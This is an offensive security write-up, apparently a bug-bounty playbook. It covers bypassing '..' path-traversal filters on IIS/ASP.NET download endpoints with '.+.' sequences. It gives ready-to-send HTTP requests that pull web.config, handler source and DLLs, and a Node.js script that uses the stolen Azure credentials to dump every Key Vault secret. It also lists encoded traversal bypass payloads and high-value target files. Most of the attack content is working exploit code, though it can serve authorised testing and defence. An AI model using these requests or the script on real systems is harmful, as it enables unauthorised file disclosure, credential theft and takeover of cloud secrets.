# IIS/ASP.NET Traversal Filter Bypass via `.+.` Normalization

## Overview

ASP.NET download endpoints (`download.aspx?f=filename`) often block `..`. Some IIS configs treat `+` as path separator → `.+.` bypasses `..`-only filters. Successful exploit → `web.config` → Azure Key Vault, Storage keys, AWS keys, DB creds.

## Indicators of Vulnerability

- File download endpoint with user-controlled filename param (`f=`, `file=`, `path=`, `name=`, `doc=`)
- Param plaintext (unencrypted, unhashed)
- Standard `../` returns HTTP 400 (filter active)
- ASP.NET on Windows/IIS
- Endpoint returns file contents directly
- `.ashx`/`.aspx` source served when requested by name

## Variant 1: `.+.` Dot-Plus-Dot Filter Bypass to `web.config` Disclosure

1. Confirm endpoint serves arbitrary files (request its own source).
2. Verify `../` blocked (HTTP 400).
3. Substitute `..` → `.+.`; test one level up.
4. Add `.+./` segments to app root.
5. Request `web.config` for `<connectionStrings>`, `<appSettings>` secrets.
6. Enumerate `/bin/` DLLs, `.ashx` handlers.

**Step 1 — Confirm arbitrary file read:**

```http
GET /utility/download.aspx?f=download.aspx HTTP/1.1
Host: target.example.com
```

Response = raw `download.aspx` source.

**Step 2 — Verify filter:**

```http
GET /utility/download.aspx?f=../../web.config HTTP/1.1
Host: target.example.com
```

HTTP 400 → `..` blacklist active.

**Step 3 — Test `.+.` bypass:**

```http
GET /utility/download.aspx?f=.+./utility/download.aspx HTTP/1.1
Host: target.example.com
```

File contents → `.+.` treated as traversal.

**Step 4 — Read `.ashx` handler:**

```http
GET /utility/download.aspx?f=.+./.+./handlers/example.ashx HTTP/1.1
Host: target.example.com
```

**Step 5 — Download DLL:**

```http
GET /utility/download.aspx?f=.+./.+./bin/AppName.dll HTTP/1.1
Host: target.example.com
```

Decompile with dnSpy/ILSpy → source, endpoints, hardcoded secrets.

**Step 6 — Read `web.config`:**

```http
GET /utility/download.aspx?f=.+./.+./web.config HTTP/1.1
Host: target.example.com
```

```xml
<connectionStrings>
    <add connectionString="server=db.target.example.com;password=PLAINTEXT_PASSWORD" />
</connectionStrings>

<appSettings>
    <add key="keyVaultDataPlaneUri" value="https://vault.vault.azure.net/" />
    <add key="keyVaultClientId" value="AZURE_APP_CLIENT_ID" />
    <add key="keyVaultClientSecretIdentifier" value="AZURE_CLIENT_SECRET" />
    <add key="keyVaultClientTenantName" value="AZURE_TENANT_ID" />
    <add key="StorageAccountKey" value="BASE64_STORAGE_KEY" />
    <add key="AWSAccessKey" value="AKIAIOSFODNN7EXAMPLE" />
    <add key="MachineKey" value="HEX_KEY" />  <!-- ViewState signing key — enables deserialization attacks -->
</appSettings>
```

## Variant 2: Azure Key Vault Credential Escalation

When `web.config` has Key Vault creds, auth to Azure AD + enumerate vault secrets. Escalates file read → full secrets disclosure.

```javascript
// npm install azure-keyvault adal-node
var KeyVault = require('azure-keyvault');
var AuthenticationContext = require('adal-node').AuthenticationContext;

var clientId     = "AZURE_APP_CLIENT_ID";
var clientSecret = "AZURE_CLIENT_SECRET";
var vaultUri     = "https://vault.vault.azure.net/";

var authenticator = function (challenge, callback) {
    var context = new AuthenticationContext(challenge.authorization);
    return context.acquireTokenWithClientCredentials(
        challenge.resource, clientId, clientSecret,
        function (err, tokenResponse) {
            var authValue = tokenResponse.tokenType + ' ' + tokenResponse.accessToken;
            return callback(null, authValue);
        }
    );
};

var client = new KeyVault.KeyVaultClient(new KeyVault.KeyVaultCredentials(authenticator));
client.getSecrets(vaultUri).then(console.log);
```

Vault typically contains: FTP creds, DB passwords, API keys, signing certs, service-to-service tokens.

## Validation

**CONFIRM:**
```http
GET /utility/download.aspx?f=.+./utility/download.aspx HTTP/1.1
Host: target.example.com
```
Response must contain ASP.NET source (not error/redirect).

**EXPLOIT:**
```http
GET /utility/download.aspx?f=.+./.+./web.config HTTP/1.1
Host: target.example.com
```
Confirm valid XML with `<configuration>`, `<appSettings>`, `<connectionStrings>`.

**POC — Variant 1:**
```
Traversal payload: .+./.+./web.config
Result: web.config contents with cloud credentials
Severity: P1
```

**POC — Variant 2:**
```
1. Extract keyVaultClientId + keyVaultClientSecret + keyVaultDataPlaneUri from web.config
2. Run Key Vault enumeration script
3. Output: all secret names and values
Severity: P1
```

## Reconnaissance

```bash
# High-value ASP.NET target files:
# web.config            — connection strings, API keys, Azure/AWS creds, MachineKey
# /bin/*.dll            — compiled source (decompile with dnSpy/ILSpy)
# *.ashx                — HTTP handler source
# Global.asax           — application lifecycle hooks
# App_Data/*.mdf        — SQL Server database files
```

## Traversal Bypass Patterns (Windows/IIS)

```
..              standard — blocked if filter active
..\             backslash (Windows native)
..%2f           URL-encoded forward slash
..%5c           URL-encoded backslash
%2e%2e%2f       fully URL-encoded ../
..%252f         double URL-encoded (bypass single-decode filters)
.+./            character insertion — IIS treats + as separator
. ./            space insertion
.././           extra dot insertion
```

Note: `.+.` env-specific; not reproduced on every ASP.NET. When fails, iterate full list with Caido Automate.

## Key Takeaways

- `.+.` exploits IIS/Windows normalization: `+` treated as `/` → `.+.` = `../` while bypassing `..` blacklist.
- `web.config` = highest-value file — DB creds, MachineKey (ViewState deserialization), cloud SP creds.
- Code-behind (`.aspx.cs`) compiled into DLLs; not directly readable. Target `/bin/*.dll`, decompile with dnSpy/ILSpy.
- Azure ASP.NET + Key Vault creds in `web.config` → escalate P2/P3 file read → P1 full secrets disclosure.
